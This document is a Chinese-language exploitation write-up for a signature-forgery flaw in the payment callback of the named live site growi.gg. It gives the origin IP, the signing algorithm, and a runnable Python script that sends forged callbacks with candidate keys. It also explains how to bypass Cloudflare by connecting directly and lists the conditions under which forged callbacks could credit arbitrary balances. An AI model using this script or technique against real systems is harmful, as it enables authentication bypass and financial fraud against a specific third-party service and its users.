# growi.gg ZebrasMarket 回调签名伪造（密钥未配置 → 字面 "undefined"）

## 结论（一句话）
`/api/callback/zebrasmarket` 的签名密钥取自 `process.env.ZEBRASMARKET_API_KEY`，线上未配置，Node 将其拼成字符串 `"undefined"`；因此**任何人无需任何凭据即可离线算出合法 signature**，实测伪造请求返回 `200 {"success":true}`。本轮因上游通道未配置而**未产生入账**（balance 0→0）。

## 前置条件
- 任意网络可达目标（可经 Cloudflare，也可直连源站 IP；示例为 206.189.127.191:443，Host: growi.gg，TLS SNI 用 IP 亦可）。
- 无需账号 / 登录态 / Cookie / JWT / IP 白名单。
- 需要知道一个 orderId（任意字符串即可用于测签名；要真入账则必须是库中已存在且 state=created 的交易单号）。

## 签名算法（源码 utils/callback.js 的语义）
```
signature = sha256( concat( data 的 key 按字典序排序后，跳过 key=="signature" 与非标量(object) 的 value ) + process.env.ZEBRASMARKET_API_KEY )
```
- 排序是 `Object.keys(data).sort()`（字典序，非递归）。
- 只拼 value、不拼 key、不加分隔符。
- 线上 `ZEBRASMARKET_API_KEY` 未配置 → 末段为字面 `"undefined"`。

等价的验证脚本（36 候选 key oracle，可直接跑）：
```python
import json, hashlib, ssl, http.client

HOST_IP   = "206.189.127.191"
SNI_HOST  = "growi.gg"
PATH      = "/api/callback/zebrasmarket"
ORDER_ID  = "probe-13517-sig"

CANDIDATES = ["undefined", "null", "", "zebrasmarket", "ZEBRASMARKET",
              "zebrasmarket_api_key", "api_key", "apikey", "secret",
              "growi", "growi.gg", "growi_secret", "key", "token",
              "partner", "partner_key", "merchant", "merchant_key",
              "0", "false", "None", "none", "test", "demo", "sandbox",
              "changeme", "password", "default", "prod", "production",
              "zebras", "market", "zebras_market", "api", "callback",
              "credit", "deposit"]

def sign(data: dict, key: str) -> str:
    s = "".join(str(data[k]) for k in sorted(data) if k != "signature" and not isinstance(data[k], (dict, list)))
    return hashlib.sha256((s + key).encode()).hexdigest()

def probe(sig):
    body = json.dumps({"orderId": ORDER_ID, "signature": sig})
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    conn = http.client.HTTPSConnection(HOST_IP, 443, context=ctx, timeout=20)
    conn.request("GET", PATH, body, {"Host": SNI_HOST, "Content-Type": "application/json"})
    r = conn.getresponse(); raw = r.read().decode(errors="replace"); conn.close()
    return r.status, raw

base = {"orderId": ORDER_ID}
for k in CANDIDATES:
    st, raw = probe(sign(base, k))
    if st == 200 and '"success":true' in raw.replace(" ", ""):
        print(f"[HIT] key={k!r} -> {st} {raw}")
    else:
        print(f"[miss] key={k!r} -> {st} {raw[:80]}")
```

## 三态判据（缺一不可，避免误判为“无校验放行”）
| 请求 | 预期 | 说明 |
|---|---|---|
| body 无 signature | `500 Cannot read properties of undefined (reading 'toString')` | 证明 handler 存在并会做签名拼接/比较 |
| signature 随机值 | `500 Your provided signature is invalid.` | 阴性对照：校验真实生效 |
| signature = sha256(orderId + "undefined") | `200 {"success":true}` | 密钥为字面 undefined，签名被接受 |

只有第三态 200、前两态分别报对应错误，才能判定“签名可伪造”而不是“根本不校验”。

## 通道开启情况确认
```
GET /api/general/settings HTTP/1.1
Host: growi.gg
```
→ 200，`settings.credit={"deposit":{"enabled":true},"withdraw":{"enabled":false}}`

## 影响边界（必须如实写清）
- **已成立**：回调签名可被任意人伪造（authentication bypass）。
- **未成立（本轮）**：没有产生入账。原因：上游 ZebrasMarket partner 未配置（`partner/undefined/trade_url`），且 `api.zebrasmarket.com` 在服务端 `getaddrinfo ENOTFOUND`，`sendCreditDeposit` 无法创建 `state=created` 的 `CreditTransaction`；回调只有匹配到该交易时才 `$inc balance`。
- **潜在升级条件**：一旦通道被重新配置，或库中存在遗留的 `state=created` 交易，伪造回调即可按任意 `value` 铸币（本条发现记录口径 amount ≈ value × 3333）。利用前必须先确认存在可匹配交易，否则只有 200 空转。
- 影响等级判定为 low 的依据就是“签名绕过成立但当前无可入账对象”。

## 失败时的常见原因
1. 返回 `500 Cannot read properties of undefined (reading 'toString')` → 请求 body 没被解析（缺 `Content-Type: application/json`，或 body 非 JSON）。
2. 返回 `500 Your provided signature is invalid.` → 拼接规则不对：必须按 key 字典序、只拼标量 value、不加分隔符、末尾直接接 `"undefined"`；JSON 数字/布尔要与服务端序列化一致。
3. 返回 200 但余额不变 → 签名之外还有业务条件：orderId 未匹配 `state=created` 的 CreditTransaction，或通道 upstream 不可用（本条即此情形）。
4. 走 Cloudflare 时出现 403/挑战 → 改为直连源站 IP 并设置 `Host: growi.gg`。

## 同产品其他回调的对照（避免走错路）
`/api/offerwall/theoremreach` 的回调用 HMAC-SHA1 + 独立服务端 secret，已实测 1500+ 个无密钥候选全部 403 `bad hash`，**不存在**同类“密钥缺失”问题；不要把本条的 `"undefined"` 手法套到该端点上。
